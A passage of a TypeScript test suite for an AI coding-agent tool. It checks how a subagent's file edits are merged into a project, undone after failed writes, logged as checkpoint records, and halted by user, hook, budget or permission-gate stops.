      const real = vi.mocked(writeMerge).getMockImplementation()!;
      vi.mocked(writeMerge).mockImplementationOnce((copy, target, folder, plan, opts) =>
        real(copy, target, folder, plan, {
          ...opts,
          step: (at, rel) => {
            if (at === "read" && rel === "b.txt") throw new Error("the disk is full");
          },
        }),
      );
      expect(await w.write().done).toEqual({ state: "done", text: `done\n\n${nothingMerged("t1", "writing failed and every change was undone (the disk is full)", true)}` });
      expect([file(w.project, "a.txt"), existsSync(path.join(w.project, "b.txt"))]).toEqual(["ONE\ntwo\nthree\nfour\nfive\n", false]);
      await w.session!.send("second");
      const two = await restoring(w, 2);
      expect([two.got.kind, two.asked, file(w.project, "a.txt")]).toEqual(["done", [], "ONE\ntwo\nthree\nfour\nfive\n"]);
      const one = await restoring(w, 1);
      expect(one.got).toMatchObject({ kind: "done", put: 1, notPut: [] });
      expect([one.asked, file(w.project, "a.txt")]).toEqual([[], ORIGINAL]);
    });

    // Release 12b plan, step 31 (answers 110 and 111): the merge's log names each file's record (the session's folder,
    // the store's place, the change's id, key and copy), so a launch's undo of a merge a crash cut off can take back the
    // records of the files it put back (writerCopy.ts, recoverWriters).
    it("gives the merge each file's record, as announced, for its log's first row", async () => {
      const lead = new FakeProvider("a", turns(reply("ok")));
      const worker = new FakeProvider("w", turns(edit("w1", "five", "FIVE"), callTool("w2", "write_file", { path: "b.txt", content: "b\n" }), reply("done")));
      const w = await merging({ worker, lead });
      await w.session!.send("first");
      const real = vi.mocked(writeMerge).getMockImplementation()!;
      let given: unknown;
      vi.mocked(writeMerge).mockImplementationOnce((copy, target, folder, plan, opts) => ((given = opts.records), real(copy, target, folder, plan, opts)));
      expect((await w.write().done).text).toBe("done\n\nMerged 2 files from t1: a.txt, b.txt (added).");
      const about = listed(w.folder).filter((r) => r.t === "about") as unknown as { id: string; path: string; copy?: { name: string } }[];
      const byPath = (rel: string) => about.find((r) => r.path === path.join(realpathSync.native(w.project), rel))!;
      expect(given).toEqual(
        ["a.txt", "b.txt"].map((rel) => {
          const r = byPath(rel);
          return { path: rel, record: { folder: w.folder, place: "off", id: r.id, path: r.path, ...(typeof r.copy === "object" && { copy: r.copy.name }) } };
        }),
      );
    });

    // Review of step 31 (answer 112, finding 2): the live undo's records, taken back as it ends, are marked so in its
    // log, so a launch after the session has ended takes none of them back again.
    it("leaves a later launch nothing to take back again of a merge undone while the session ran", async () => {
      const lead = new FakeProvider("a", turns(reply("ok")));
      const worker = new FakeProvider("w", turns(edit("w1", "five", "FIVE"), callTool("w2", "write_file", { path: "b.txt", content: "b\n" }), reply("done")));
      const w = await merging({ worker, lead });
      await w.session!.send("first");
      const real = vi.mocked(writeMerge).getMockImplementation()!;
      vi.mocked(writeMerge).mockImplementationOnce((copy, target, folder, plan, opts) =>
        real(copy, target, folder, plan, {
          ...opts,
          step: (at, rel) => {
            if (at === "read" && rel === "b.txt") throw new Error("the disk is full");
          },
        }),
      );
      await w.write().done;
      const rows = readFileSync(path.join(w.folder, "checkpoints", "list.jsonl"), "utf8");
      expect(rows.split("\n").filter((l) => l.includes('"never"'))).toHaveLength(2);
      // The session's process gone, as after its end.
      const record = path.join(w.copyOf(), "record.json");
      writeFileSync(record, JSON.stringify({ ...JSON.parse(readFileSync(record, "utf8")), pid: NO_PID }));
      const docker = vi.fn(async () => "missing" as const);
      await recoverWriters({ data: w.data, run: docker });
      expect(docker).toHaveBeenCalled(); // asked only for a copy whose session has ended, so the launch did look at this one
      expect(readFileSync(path.join(w.folder, "checkpoints", "list.jsonl"), "utf8")).toBe(rows);
    });

    // Review of step 31 (answer 113): the live undo's "taken" row could not be written, and the session then recorded a
    // later edit of the same file; a launch after the session has ended finishes the take-back, and a record already
    // taken back is not taken back again, so the file's last-known state stays the later edit's.
    it("leaves the later edit's state when the live undo's taken row failed and a launch repeats the take-back", async () => {
      const lead = new FakeProvider("a", turns(edit("c1", "one", "ONE"), reply("edited"), edit("c2", "two", "TWO"), reply("edited again")));
      const worker = new FakeProvider("w", turns(edit("w1", "five", "FIVE"), callTool("w2", "write_file", { path: "b.txt", content: "b\n" }), reply("done")));
      const w = await merging({ worker, lead });
      await w.session!.send("first");
      const real = vi.mocked(writeMerge).getMockImplementation()!;
      vi.mocked(writeMerge).mockImplementationOnce(async (copy, target, folder, plan, opts) => {
        const got = await real(copy, target, folder, plan, {
          ...opts,
          step: (at, rel) => {
            if (at === "read" && rel === "b.txt") throw new Error("the disk is full");
          },
        });
        // The log named where it is not, so the "taken" row cannot be written.
        return got.kind === "undone" ? { ...got, log: `${got.log}.gone` } : got;
      });
      await w.write().done;
      await w.session!.send("second");
      expect(file(w.project, "a.txt")).toBe("ONE\nTWO\nthree\nfour\nfive\n");
      const record = path.join(w.copyOf(), "record.json");
      writeFileSync(record, JSON.stringify({ ...JSON.parse(readFileSync(record, "utf8")), pid: NO_PID }));
      const taken = () => readFileSync(path.join(w.copyOf(), "merge-1.jsonl"), "utf8").includes('"taken"');
      expect(taken()).toBe(false);
      await recoverWriters({ data: w.data, run: async () => "missing" });
      expect(taken()).toBe(true); // the launch's own row: it did repeat the take-back
      const two = await restoring(w, 2);
      expect([two.got.kind, two.asked, file(w.project, "a.txt")]).toEqual(["done", [], "ONE\ntwo\nthree\nfour\nfive\n"]);
    });

    // As the lead's own write is refused when no record of it can be kept anywhere (release 9's Q20 (a)).
    it("refuses a merge with nothing written when a file's record cannot be kept anywhere, taking back those already announced", async () => {
      const top = privateTemp("tachi-merge-record-");
      const data = path.join(top, "data");
      vi.stubEnv("TACHI_DATA_DIR", data);
      const project = path.join(top, "project");
      mkdirSync(project);
      writeFileSync(path.join(project, "a.txt"), ORIGINAL);
      const gate = new PermissionGate("project", async () => true, undefined, { root: project });
      const told: [string, unknown][] = [];
      // The fast-merge plan, step 8: the session's many-files form, asked once with every file, its answers ending at the
      // file refused.
      const asked: string[][] = [];
      const record = () => async (abs: string[]) => {
        const names = abs.map((a) => path.basename(a));
        asked.push(names);
        return names.slice(0, names.indexOf("b.txt") + 1).map((name) => ({ ...(name === "b.txt" && { refused: "no record of b.txt could be kept" }), ended: (how: unknown) => void told.push([name, how]) }));
      };
      const worker = new FakeProvider("w", turns(edit("w1", "five", "FIVE"), callTool("w2", "write_file", { path: "b.txt", content: "b\n" }), reply("done")));
      const merge: Kit["merge"] = (copy, answer, w) =>
        mergeCopy(copy, answer, w, { gate, folder: project, data, where: WHERE.project, filesChanged: () => {}, say: () => {}, record });
      const kit: Kit = { folder: project, data, session: () => "s1", tools: WRITER_TOOLS, instructions: "", merge };
      const tasks = new Tasks({ bus: new Bus(), max: 8, worker: () => worker, system: "sub", tools: SUBAGENT_TOOLS, ctx: { root: project, executor: new LocalExecutor(), workspace: new LocalWorkspace(project), gate }, kit });
      const got = await tasks.start("change things", { description: "edit", background: false, writes: true }).done;
      expect(got.text).toBe(`done\n\n${nothingMerged("t1", "writing failed and every change was undone (no record of b.txt could be kept)", true)}`);
      expect([file(project, "a.txt"), existsSync(path.join(project, "b.txt"))]).toEqual([ORIGINAL, false]);
      expect(told).toEqual([["a.txt", "never"]]);
      expect(asked).toEqual([["a.txt", "b.txt"]]);
    });

    // The fast-merge plan, step 10c: a recorder over a real store in the session's folder that offers, or not, to end
    // its records at once (`all`), as Session.recordMergeMany offers it when its store batches; it refuses the file named
    // `refuse` as the session does, that file's announcement taken back. `seen`: each ending it was given, file by file
    // or all at once.
    function storeRecorder(store: Checkpoints, folder: string, all: boolean, refuse?: string) {
      const seen: unknown[] = [];
      const record = () => async (abs: string[]): Promise<Recordings> => {
        const told: Recording[] = [];
        await store.beforeMany(folder, 1, abs, (a) => {
          const name = path.basename(a.change.path);
          if (name === refuse) {
            store.never(folder, a.change);
            told.push({ refused: `no record of ${name} could be kept`, ended: () => {} });
            return false;
          }
          told.push({
            change: { folder, place: store.place, ...a.change },
            ended: (how) => {
              seen.push([name, how]);
              if (how === "never") store.never(folder, a.change);
              else if (how !== "threw") store.ended(folder, a.change, how.sha256, how.exec);
            },
          });
          return true;
        });
        if (!all) return told;
        const endAll = (hows: Ending[]) => {
          seen.push(["all", hows]);
          store.endedMany(folder, hows.map((how, k) => ({ change: told[k]!.change!, how })), () => {});
        };
        return Object.assign(told, { endAll });
      };
      return { record, seen };
    }
    // A writer's merge of a.txt changed, b.txt and c.txt added, recorded by storeRecorder; `written`, when given, is the
    // write's answer instead of a real write. The list's rows afterwards, each its kind and file.
    async function recordedMerge(o: { all: boolean; refuse?: string; written?: (log: string) => Written }) {
      const top = privateTemp("tachi-merge-record-");
      const data = path.join(top, "data");
      vi.stubEnv("TACHI_DATA_DIR", data);
      const project = path.join(top, "project");
      mkdirSync(project);
      writeFileSync(path.join(project, "a.txt"), ORIGINAL);
      const folder = path.join(top, "sessions", "s1");
      const { record, seen } = storeRecorder(new Checkpoints(new LocalWorkspace(project), "off"), folder, o.all, o.refuse);
      const written = o.written;
      if (written) vi.mocked(writeMerge).mockImplementationOnce(async () => written(path.join(top, "no-log.jsonl")));
      const gate = new PermissionGate("project", async () => true, undefined, { root: project });
      const worker = new FakeProvider(
        "w",
        turns(edit("w1", "five", "FIVE"), callTool("w2", "write_file", { path: "b.txt", content: "b\n" }), callTool("w3", "write_file", { path: "c.txt", content: "c\n" }), reply("done")),
      );
      const merge: Kit["merge"] = (copy, answer, w) =>
        mergeCopy(copy, answer, w, { gate, folder: project, data, where: WHERE.project, filesChanged: () => {}, say: () => {}, record });
      const kit: Kit = { folder: project, data, session: () => "s1", tools: WRITER_TOOLS, instructions: "", merge };
      const tasks = new Tasks({ bus: new Bus(), max: 8, worker: () => worker, system: "sub", tools: SUBAGENT_TOOLS, ctx: { root: project, executor: new LocalExecutor(), workspace: new LocalWorkspace(project), gate }, kit });
      const got = await tasks.start("change things", { description: "edit", background: false, writes: true }).done;
      return { got, seen, rows: listed(folder).map((r) => [r.t, path.basename(r.path)]) };
    }

    it("ends a merge's records through the recorder's one call when it offers it, the list then holding what the per-file route leaves, for a merge done, undone with a file left alone, and not undone", async () => {
      const endings: [string, ((log: string) => Written) | undefined, string[][]][] = [
        ["done", undefined, [["ended", "a.txt"], ["ended", "b.txt"], ["ended", "c.txt"]]],
        // b.txt the one file the undo had to leave changed: it gets no row.
        ["undone", (log) => ({ kind: "undone", log, backups: "", error: "the disk is full", changed: ["b.txt"] }), [["never", "a.txt"], ["never", "c.txt"]]],
        ["notUndone", (log) => ({ kind: "notUndone", log, backups: "", error: "the disk is full", undoError: "the undo failed", changed: [], notPut: [] }), []],
      ];
      for (const [kind, written, after] of endings) {
        const one = await recordedMerge({ all: false, ...(written && { written }) });
        const all = await recordedMerge({ all: true, ...(written && { written }) });
        expect([kind, all.got.text]).toEqual([kind, one.got.text]);
        expect([kind, all.seen]).toEqual([kind, [["all", (one.seen as [string, Ending][]).map(([, how]) => how)]]]);
        expect([kind, (one.seen as [string, Ending][]).map(([name]) => name)]).toEqual([kind, ["a.txt", "b.txt", "c.txt"]]);
        expect([kind, all.rows]).toEqual([kind, one.rows]);
        expect([kind, all.rows.slice(3)]).toEqual([kind, after]);
      }
    });

    it("takes back the files before a refused one through the recorder's one call, the list holding the refused file's about row and then its never row", async () => {
      const r = await recordedMerge({ all: true, refuse: "b.txt" });
      expect(r.got.text).toBe(`done\n\n${nothingMerged("t1", "writing failed and every change was undone (no record of b.txt could be kept)", true)}`);
      expect(r.seen).toEqual([["all", ["never"]]]);
      expect(r.rows).toEqual([
        ["about", "a.txt"],
        ["about", "b.txt"],
        ["never", "b.txt"],
        ["never", "a.txt"],
      ]);
    });

    // Pinned: a merge on the host is recorded and ended row by row, as its session's store does not batch.
    it("ends a host merge's records file by file through the real session, as today", async () => {
      const endedMany = vi.spyOn(Checkpoints.prototype, "endedMany");
      const ended = vi.spyOn(Checkpoints.prototype, "ended");
      onTestFinished(() => {
        endedMany.mockRestore();
        ended.mockRestore();
      });
      const lead = new FakeProvider("a", turns(reply("ok")));
      const worker = new FakeProvider("w", turns(edit("w1", "five", "FIVE"), callTool("w2", "write_file", { path: "b.txt", content: "b\n" }), reply("done")));
      const w = await merging({ worker, lead });
      await w.session!.send("first");
      expect((await w.write().done).text).toBe("done\n\nMerged 2 files from t1: a.txt, b.txt (added).");
      expect([endedMany.mock.calls.length, ended.mock.calls.length]).toEqual([0, 2]);
      expect(listed(w.folder).map((r) => r.t)).toEqual(["about", "about", "ended", "ended"]);
    });

    it("keeps the writer running or waiting in every W76 state through its merge", async () => {
      const seen: [string, string][] = [];
      const w = await merging({ worker: writing("new.txt", "hi\n"), mode: "ask" });
      w.bus.on("tasks", () => {
        const t = w.tasks.all[0] as SubagentTask | undefined;
        if (t?.stage) seen.push([t.stage, t.state]);
      });
      expect((await w.write().done).state).toBe("done");
      expect([...new Set(seen.map(([stage]) => stage))]).toEqual(["copying", "answer", "toMerge", "checking", "writing"]);
      expect(seen.filter(([, state]) => state !== "running" && state !== "waiting")).toEqual([]);
    });
  });

  // Release 13a plan-stage2c, piece 5a: how a loop's round ended, told beside its merge's own result (D10). The question's
  // yes, no and Ctrl-C are the window's (keyRouting.ts): Ctrl-C answers no, then stops the question's owner, the merge's.
  describe("a loop's round and its merge", () => {
    const MERGED = "done\n\nMerged 1 file from t1: new.txt (added).";
    const notMerged = (why: string) => `done\n\n${nothingMerged("t1", why, true)}`;
    // A round adding new.txt, its model done and its merge question open.
    async function asking() {
      let answer!: (yes: boolean) => void;
      const w = await merging({
        worker: writing("new.txt", "hi\n"),
        mode: "ask",
        onAsk: (q) =>
          new Promise<boolean>((resolve) => {
            answer = resolve;
            q.owner!.signal.addEventListener("abort", () => resolve(false), { once: true });
          }),
      });
      const t = w.tasks.start("change things", { description: "loop round 1", background: true, writes: true, round: {} });
      await vi.waitFor(() => expect(w.merges()).toHaveLength(1), { timeout: COPY_WAIT_MS });
      return { w, t, answer: (yes: boolean) => answer(yes), owner: () => w.merges()[0]!.owner! };
    }

    it("loop round: a yes or a no to its merge question is no stop", async () => {
      for (const yes of [true, false]) {
        const { w, t, answer } = await asking();
        answer(yes);
        expect(await t.done).toEqual({ state: "done", text: yes ? MERGED : notMerged(NOT_MERGED.userNo) });
        expect(t.round).toEqual(yes ? { merged: true } : {});
        expect(existsSync(path.join(w.project, "new.txt"))).toBe(yes);
      }
    });

    it.each(["user", "tool"] as const)("loop round: a stop by the %s while its merge question is open, its model having answered, is told", async (by) => {
      const { w, t } = await asking();
      expect(w.tasks.stop("t1", by)).toBe(true);
      expect(await t.done).toEqual({ state: "done", text: notMerged(NOT_MERGED.cancelled) });
      expect(t.round).toEqual({ stoppedBy: by });
      expect(existsSync(path.join(w.project, "new.txt"))).toBe(false);
      expect([w.tasks.wakes(), w.tasks.take()]).toEqual([false, []]);
    });

    it("loop round: Ctrl-C at its merge question is the user's stop", async () => {
      const { w, t, answer, owner } = await asking();
      answer(false);
      owner().stop();
      expect(await t.done).toEqual({ state: "done", text: notMerged(NOT_MERGED.cancelled) });
      expect(t.round).toEqual({ stoppedBy: "user" });
      expect(existsSync(path.join(w.project, "new.txt"))).toBe(false);
    });

    it("loop round: a stop while its merge is checked, just before the write, is told, and nothing is merged", async () => {
      const held = holdMerge("check");
      const w = await merging({ worker: writing("new.txt", "hi\n") });
      const t = w.tasks.start("change things", { description: "loop round 1", background: true, writes: true, round: {} });
      await held.reached();
      expect(w.tasks.stop("t1")).toBe(true);
      held.free();
      expect(await t.done).toEqual({ state: "done", text: notMerged(NOT_MERGED.cancelled) });
      expect(t.round).toEqual({ stoppedBy: "user" });
      expect(existsSync(path.join(w.project, "new.txt"))).toBe(false);
    });

    it("loop round: a stop once its merge is being written is told, and the write is finished", async () => {
      const held = holdMerge("write");
      const w = await merging({ worker: writing("new.txt", "hi\n") });
      const t = w.tasks.start("change things", { description: "loop round 1", background: true, writes: true, round: {} });
      await held.reached();
      expect(w.tasks.stop("t1")).toBe(true);
      held.free();
      expect(await t.done).toEqual({ state: "done", text: MERGED });
      expect(t.round).toEqual({ stoppedBy: "user", merged: true });
      expect(file(w.project, "new.txt")).toBe("hi\n");
    });

    // The stop comes as the write is made, whose result is then `how`'s; the project holds none of its changes, or not all.
    const start = (w: Awaited<ReturnType<typeof merging>>) =>
      w.tasks.start("change things", { description: "loop round 1", background: true, writes: true, round: {} });
    const unmade = { log: "", backups: "", error: "the disk is full", changed: [] };
    const HOW: [string, Written | "a step fails", string][] = [
      ["was refused", { kind: "refused", why: "the disk is full" }, "every change was undone"],
      ["failed and was undone", "a step fails", "every change was undone"],
      ["failed and was not all undone", { kind: "notUndone", ...unmade, undoError: "the undo failed", notPut: [] }, "not every change could be undone"],
    ];
    it.each(HOW)("loop round: a stop during a write that %s does not mark it merged", async (_name, how, why) => {
      const w = await merging({ worker: writing("new.txt", "hi\n") });
      const real = vi.mocked(writeMerge).getMockImplementation()!;
      vi.mocked(writeMerge).mockImplementationOnce(async (copy, target, folder, plan, opts) => {
        w.tasks.stop("t1");
        if (how !== "a step fails") return how;
        return real(copy, target, folder, plan, { ...opts, step: () => { throw new Error("the disk is full"); } });
      });
      const t = start(w);
      expect((await t.done).text).toContain(why);
      expect(t.round).toEqual({ stoppedBy: "user" });
      expect(existsSync(path.join(w.project, "new.txt"))).toBe(false);
    });

    it("loop round: a stop during a merge that leaves a file out does not mark it merged", async () => {
      const worker = new FakeProvider("w", turns(
        callTool("c1", "write_file", { path: "new.txt", content: "hi\n" }),
        callTool("c2", "write_file", { path: ".vscode/settings.json", content: "{}\n" }),
        reply("done"),
      ));
      const w = await merging({ worker, onAsk: (q) => !q.summary.startsWith("merge ") });
      const real = vi.mocked(writeMerge).getMockImplementation()!;
      vi.mocked(writeMerge).mockImplementationOnce((...a) => (w.tasks.stop("t1"), real(...a)));
      const t = start(w);
      expect((await t.done).text).toContain("Merged 1 file from t1: new.txt (added).\nNot merged: .vscode/settings.json");
      expect(t.round).toEqual({ stoppedBy: "user" });
    });

    it("loop round: one that changed no file is not marked merged, stopped at its merge or not", async () => {
      for (const stop of [true, false]) {
        const w = await merging({
          worker: new FakeProvider("w", turns(reply("done"))),
          wrap: (merge) => (...a) => (stop && w.tasks.stop("t1"), merge(...a)),
        });
        const t = start(w);
        expect((await t.done).text).toBe("done\n\nt1 changed no file, so there was nothing to merge.");
        expect(t.round).toEqual(stop ? { stoppedBy: "user" } : {});
      }
    });

    it.each([["yes", true], ["no", false]] as const)("loop round: a spending stop during its merge question leaves it open; answered %s, the merge is as answered and the limit is told", async (_name, yes) => {
      const { w, t, answer } = await asking();
      const stopped = w.tasks.budgetStop("cost");
      await new Promise((resolve) => setTimeout(resolve, 50));
      expect([t.state, t.stage, w.merges().length, owner(w)]).toEqual(["running", "answer", 1, false]);
      answer(yes);
      expect(await t.done).toEqual({ state: "done", text: yes ? MERGED : notMerged(NOT_MERGED.userNo) });
      await stopped;
      expect(t.round).toEqual({ limit: "cost", ...(yes ? { merged: true } : {}) });
      expect(existsSync(path.join(w.project, "new.txt"))).toBe(yes);
    });
    const owner = (w: Awaited<ReturnType<typeof merging>>) => w.merges()[0]!.owner!.signal.aborted;

    it("loop round: a spending stop and then the user's, at an open merge question, are both told", async () => {
      const { w, t } = await asking();
      const stopped = w.tasks.budgetStop("cost");
      expect(w.tasks.stop("t1")).toBe(true);
      expect(await t.done).toEqual({ state: "done", text: notMerged(NOT_MERGED.cancelled) });
      await stopped;
      expect(t.round).toEqual({ limit: "cost", stoppedBy: "user" });
    });
  });
});

// Codex's review of release 12b (answers.md, answer 130): with the sandbox off, the lead's places among kept writer
// copies are those of the conversation open now, listed afresh when the window switches conversation (cli.tsx).
describe("the lead's places among kept writer copies", () => {
  it("adds a copy kept for the open conversation only, and holds only the next conversation's after a switch", async () => {
    const project = realpathSync.native(tempDir("tachikoma-lead-kept-"));
    const data = realpathSync.native(tempDir("tachikoma-lead-kept-data-"));
    writeFileSync(path.join(project, "a.txt"), "a\n");
    const take = async (session: string, id: string) => {
      const got = await writerCopy(project, { session, id, description: id }, data, { free: async () => Number.MAX_SAFE_INTEGER });
      if ("refused" in got) throw new Error(got.refused);
      await keep(got.folder);
      return got;
    };
    const [one, other] = [await take("s1", "t1"), await take("s2", "t2")];
    const places: Place[] = [];
    let open = "s1";
    const lead = leadKept(places, data, () => open);
    lead.kept(other);
    expect(places).toEqual([]);
    lead.kept(one);
    expect(places).toEqual(keptPlaces(one));
    open = "s2";
    await lead.switched("s2");
    expect(places).toEqual(keptPlaces(other));
    open = "s3";
    await lead.switched("s3");
    expect(places).toEqual([]);
  });
});

// Step 20 (answers.md, answer 53): every changed file left out, nothing is written; the copy is kept and the lead told so
// after W67, with W71's sentence, which goes when keeping it fails.
describe("a merge with every file left out", { timeout: 30_000 }, () => {
  it("keeps the copy and tells the lead after W67 when every changed file is left out", async () => {
    const top = privateTemp("tachi-merge-out-");
    const data = path.join(top, "data");
    vi.stubEnv("TACHI_DATA_DIR", data);
    const project = path.join(top, "project");
    mkdirSync(project);
    const gate = new PermissionGate("project", async (summary) => !summary.startsWith("merge "), undefined, { root: project });
    const run = async (breakKeep: boolean) => {
      const worker = new FakeProvider("w", turns(callTool("c1", "write_file", { path: ".vscode/settings.json", content: "{}\n" }), reply("done")));
      const merge: Kit["merge"] = async (copy, answer, w) => {
        const got = await mergeCopy(copy, answer, w, { gate, folder: project, data, where: WHERE.project, filesChanged: () => {}, say: () => {} });
        if (breakKeep) rmSync(path.join(copy.folder, "manifest.pending.json"));
        return got;
      };
      const kit: Kit = { folder: project, data, session: () => (breakKeep ? "s2" : "s1"), tools: WRITER_TOOLS, instructions: "", merge };
      const tasks = new Tasks({ bus: new Bus(), max: 8, worker: () => worker, system: "sub", tools: SUBAGENT_TOOLS, ctx: { root: project, executor: new LocalExecutor(), workspace: new LocalWorkspace(project), gate }, kit });
      return (await tasks.start("change things", { description: "edit", background: false, writes: true }).done).text;
    };
    const left = "Not merged: .vscode/settings.json (protected, and the user said no).";
    expect(await run(false)).toBe(`done\n\n${left} Its copy is kept for the user's tachi review.`);
    expect(existsSync(path.join(project, ".vscode"))).toBe(false);
    expect((await keptCopies("s1", data)).map((k) => k.record.id)).toEqual(["t1"]);
    expect(await run(true)).toBe(`done\n\n${left}`);
  });
});

// Step 20 (step 18's review, F3): a merge's text that says whether the copy is kept is given whether it really was.
describe("a merge's text and the copy's real end", () => {
  it("tells the merge's text the copy was not kept when keeping it fails", async () => {
    const worker = new FakeProvider("w", turns(callTool("c1", "write_file", { path: "new.txt", content: "hi" }), reply("done")));
    const merge: Kit["merge"] = async (copy) => {
      rmSync(path.join(copy.folder, "manifest.pending.json"));
      return { text: (kept) => `kept: ${kept}`, keep: true };
    };
    const w = await world({ worker, merge });
    expect((await w.write().done).text).toBe("kept: false");
    const fine = await world({ worker: new FakeProvider("w", turns(callTool("c1", "write_file", { path: "new.txt", content: "hi" }), reply("done"))), merge: async () => ({ text: (kept) => `kept: ${kept}`, keep: true }) });
    expect((await fine.write().done).text).toBe("kept: true");
  });
});

// Step 20 (step 19's re-check): a real checkMerge's case-only rename pair, on a folder that ignores letter case, decided
// as one: a no to its protected half leaves both halves out, the other as its other half. Only the old spelling is
// marked protected (a stand-in for protectedOf, as a real protected path marks both spellings), so the pairing shows.
describe.runIf(process.platform === "win32" || process.platform === "darwin")("a real case-only rename through decide", () => {
  it("leaves both halves of a real checkMerge rename pair out when its protected half is refused", async () => {
    const worker = new Held();
    let w!: Awaited<ReturnType<typeof world>>;
    let seen: Decided | undefined;
    const merge: Kit["merge"] = async (copy) => {
      const plan = await checkMerge(copy, { host: w.project }, { protectedOf: (rel) => (rel === "Notes.txt" ? "Notes.txt" : undefined) });
      const gate = new PermissionGate("project", async () => false, undefined, { root: w.project });
      const stop = new AbortController();
      seen = await decide(plan, { gate, owner: { name: "t1 (edit)", signal: stop.signal, stop: () => stop.abort() }, writer: { id: "t1", description: "edit" }, where: WHERE.project });
      return { text: "seen", keep: false };
    };
    w = await world({ worker, merge });
    writeFileSync(path.join(w.project, "Notes.txt"), "notes\n");
    const t = w.write();
    await asked(worker, 1);
    renameSync(path.join(w.work(), "Notes.txt"), path.join(w.work(), "notes.txt"));
    worker.answer("done");
    await t.done;
    expect(seen).toMatchObject({
      kind: "merge",
      write: [],
      leftOut: [
        { path: "Notes.txt", why: LEFT_OUT.userNo },
        { path: "notes.txt", why: otherHalf("Notes.txt") },
      ],
    });
  });
});

// Release 13a plan-stage2c, piece 5a (D8, D10): one round of a timer loop in the window, a background writer started with
// `round`: nothing of it reaches the lead, it has the loop's tools and the note of the round before, a stuck one is kept
// with W74, and the task says how it ended. Its merge question's cases are in "a loop's round and its merge" above.
describe("a loop's round", { timeout: 15_000 }, () => {
  type World = Awaited<ReturnType<typeof world>>;
  const start = (w: World, round: NonNullable<Parameters<Tasks["start"]>[1]["round"]> = {}) =>
    w.tasks.start("check it", { description: "loop round 1", background: true, writes: true, round });
  const add = callTool("c1", "write_file", { path: "new.txt", content: "hi" });
  const STUCK = "Nothing was merged from t1: the model reported it was stuck. Its copy is kept for the user's tachi review.";
  const BY_USER = "t1 was stopped by the user before it finished.";
  // A PostToolUse hook that stops the subagent whose call it follows.
  function stopHook(): Hook[] {
    const own = tempDir("tachi-writers-round-");
    const script = path.join(own, "stop.cjs");
    const answer = JSON.stringify({ continue: false, stopReason: "enough" });
    writeFileSync(script, `process.stdin.resume().on("end", () => process.stdout.write(${JSON.stringify(answer)}));`);
    return [{ event: "PostToolUse", matcher: { all: true }, command: process.execPath, args: [script], async: false, where: "" }];
  }

  // Holds the lock the round's copy is kept or removed under, so the round is still ending once its model's work is over:
  // `waits` until it is, `free` lets it end.
  async function holdCopy(w: World) {
    const lock = writerLock(w.copyOf());
    const taken = () => vi.mocked(withLock).mock.calls.filter(([l]) => l === lock).length;
    let free!: () => void;
    const held = withLock(lock, () => new Promise<void>((resolve) => (free = resolve)));
    await vi.waitFor(() => expect(free).toBeTypeOf("function"));
    const before = taken();
    return {
      waits: () => vi.waitFor(() => expect(taken()).toBe(before + 1), { timeout: COPY_WAIT_MS }),
      free: () => (free(), held),
    };
  }

  const ENDS: [string, { turns?: (Turn | Error)[]; hook?: true; stop?: true }, string, string, object][] = [
    ["finished", { turns: [add, reply("done")] }, "done", "merged: done", {}],
    ["failed", { turns: [new Error("rate limited")] }, "failed", `rate limited\n\n${nothingMerged("t1", NOT_MERGED.failed, false)}`, {}],
    ["answered nothing", { turns: [add, reply(" ")] }, "failed", `it ended without an answer\n\n${nothingMerged("t1", NOT_MERGED.failed, true)}`, { noAnswer: true }],
    ["was stopped by a hook", { turns: [add, reply("done")], hook: true }, "stopped", `t1 was stopped by a hook: enough\n\n${nothingMerged("t1", NOT_MERGED.stopped, true)}`, { stoppedBy: "hook" }],
    ["was stopped by the user", { stop: true }, "stopped", `${BY_USER}\n\n${nothingMerged("t1", NOT_MERGED.stopped, false)}`, { stoppedBy: "user" }],
    ["was refused by a limit", { turns: [add, new BudgetRefusal("cost", "request")] }, "failed", `${subagentStopped("t1", "cost")}\n\n${nothingMerged("t1", NOT_MERGED.stopped, true)}`, { limit: "cost" }],
  ];
  it.each(ENDS)("loop round: one that %s leaves the lead nothing, and says how it ended", async (_name, how, state, text, round) => {
    const held = new Held();
    const w = await world({ worker: how.turns ? new FakeProvider("w", how.turns) : held, ...(how.hook ? { hooks: stopHook() } : {}) });
    const t = start(w);
    expect(t.round).toEqual({}); // marked from the start
    if (how.stop) {
      await asked(held, 1);
      w.tasks.stop("t1");
    }
    expect(await t.done).toMatchObject({ state, text });
    expect([t.state, t.answer, t.round]).toEqual([state, text, round]);
    expect([w.tasks.wakes(), w.tasks.answering(), w.tasks.take()]).toEqual([false, [], []]);
    // An ordinary background subagent beside it still wakes the lead with its answer.
    await w.tasks.start("look", { description: "look", background: true, model: new FakeProvider("b", [reply("seen")]) }).done;
    expect(w.tasks.wakes()).toBe(true);
    expect(w.tasks.take()).toEqual(["Background task t2 (look) finished:\nseen"]);
  });

  it("loop round: its own background subagent answers the round, not the lead, and is no round itself", async () => {
    const seen: { tools: string[]; messages: Message[] }[] = [];
    const worker: Provider = {
      id: "fake:w",
      complete: async (req) => {
        seen.push({ tools: req.tools.map((s) => s.name), messages: structuredClone(req.messages) });
        const first = req.messages[0]!.parts[0]!;
        if (first.type === "text" && first.text === "do a part") return reply("the part");
        const all = JSON.stringify(req.messages);
        if (!all.includes("tool_result")) return callTool("c1", "delegate", { description: "part", task: "do a part", write: true, background: true });
        return reply(all.includes("Background task t2 (part) finished") ? "all done" : "waiting");
      },
    };
    const w = await world({ worker });
    const t = start(w);
    expect(await t.done).toEqual({ state: "done", text: "merged: all done" });
    expect(JSON.stringify(seen.at(-1)!.messages.at(-1))).toContain("Background task t2 (part) finished:\\nthe part");
    const child = w.tasks.get("t2") as SubagentTask;
    expect([child.parent, child.round]).toEqual(["t1", undefined]);
    expect(seen.find((s) => JSON.stringify(s.messages[0]).includes("do a part"))!.tools).toEqual(NAMES);
    expect([w.tasks.wakes(), w.tasks.take()]).toEqual([false, []]);
  });

  it("loop round: it is offered report_stuck, and next_wait when it is handed one, both named in its prompt; an ordinary writer neither", async () => {
    const chosen: unknown[] = [];
    const nextWait = nextWaitTool(60_000, 7_200_000, (choice) => void chosen.push(choice));
    for (const [round, names] of [
      [{ nextWait }, [...NAMES, "delegate", "report_stuck", "next_wait"]],
      [{}, [...NAMES, "delegate", "report_stuck"]],
      [undefined, [...NAMES, "delegate"]],
    ] as const) {
      const worker = new Held();
      const w = await world({ worker });
      const t = w.tasks.start("check it", { background: true, writes: true, ...(round ? { round } : {}) });
      await asked(worker, 1);
      expect(worker.asked[0]!.tools.map((s) => s.name)).toEqual(names);
      expect(worker.asked[0]!.system).toBe(writerPrompt(w.work(), [...names]));
